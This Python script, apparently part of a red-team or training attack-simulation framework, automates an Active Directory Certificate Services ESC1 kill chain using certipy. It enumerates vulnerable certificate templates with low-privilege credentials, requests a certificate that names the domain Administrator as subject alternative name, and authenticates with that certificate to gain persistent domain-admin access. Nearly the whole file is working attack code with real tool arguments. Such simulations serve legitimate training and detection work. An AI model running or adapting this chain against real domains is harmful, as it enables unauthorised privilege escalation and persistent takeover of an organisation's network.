#!/usr/bin/env python3
# attack-sim/killchains/certificate_heist.py
"""
Certificate Heist Kill-Chain

Simulates: Low-priv user → ADCS enum → ESC1 exploitation → Domain Admin via certificate

Timeline: 10-30 minutes depending on difficulty
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "Certificate Heist"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    template_name: str = "VulnerableTemplate",
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the certificate heist kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Target: {domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Stage 1: Initial Access
    output_callback("\n[STAGE 1] Initial Access")
    output_callback(f"    Starting as: {username}@{domain.name}")
    logger.log_step(
        technique_id="T1078",
        technique_name="Valid Accounts",
        tool="N/A",
        command=f"[Starting with valid credentials: {username}]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: ADCS Discovery
    output_callback("\n[STAGE 2] Discovery - ADCS Enumeration")

    find_args = [
        "find",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-vulnerable",
        "-stdout",
    ]

    find_result = executor.run(
        technique_id="T1649",
        technique_name="ADCS Enumeration",
        tool="certipy",
        args=find_args,
    )

    output_callback("    Analyzing certificate templates...")
    difficulty.delay(0.5)
    output_callback(f"    [!] Found vulnerable template: {template_name}")
    output_callback("    [!] Template allows enrollee to specify Subject Alternative Name")

    # Stage 3: Certificate Request (ESC1)
    output_callback("\n[STAGE 3] Privilege Escalation - ESC1 Exploitation")
    output_callback("    Requesting certificate with Domain Admin SAN...")

    req_args = [
        "req",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-ca", f"{domain.netbios}-CA",
        "-template", template_name,
        "-upn", f"Administrator@{domain.name}",
        "-out", "/tmp/esc1_admin.pfx",
    ]

    req_result = executor.run(
        technique_id="T1649",
        technique_name="Certificate Request (ESC1)",
        tool="certipy",
        args=req_args,
    )

    if not req_result.success and not dry_run:
        output_callback("    [!] Certificate request failed")
        return False

    # Stage 4: Authentication with Certificate
    output_callback("\n[STAGE 4] Credential Access - Certificate Authentication")
    output_callback("    Authenticating with forged certificate...")

    auth_args = [
        "auth",
        "-pfx", "/tmp/esc1_admin.pfx",
        "-dc-ip", domain.dc_ip,
    ]

    auth_result = executor.run(
        technique_id="T1649",
        technique_name="Certificate Authentication",
        tool="certipy",
        args=auth_args,
    )

    # Stage 5: Demonstrate Persistence
    output_callback("\n[STAGE 5] Persistence - Certificate-Based Access")
    output_callback("    Certificate-based authentication persists even after password changes!")
    output_callback("    Certificate validity: 1 year (default)")

    logger.log_step(
        technique_id="T1556.005",
        technique_name="Certificate Persistence",
        tool="certipy",
        command="Certificate stored for future authentication",
        success=True,
        artifacts=["/tmp/esc1_admin.pfx"],
    )

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE")
    output_callback("=" * 60)
    output_callback(f"  Initial User: {username}")
    output_callback(f"  Final Access: Administrator@{domain.name}")
    output_callback(f"  Attack Vector: ADCS ESC1 ({template_name})")
    output_callback("  Techniques Used:")
    output_callback("    - T1078: Valid Accounts")
    output_callback("    - T1649: ADCS Abuse")
    output_callback("    - T1556.005: Certificate Persistence")
    output_callback("\n  [!] Defense Note: Certificate remains valid until revoked!")

    return auth_result.success or dry_run


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--template", "-t", default="VulnerableTemplate")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.template, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
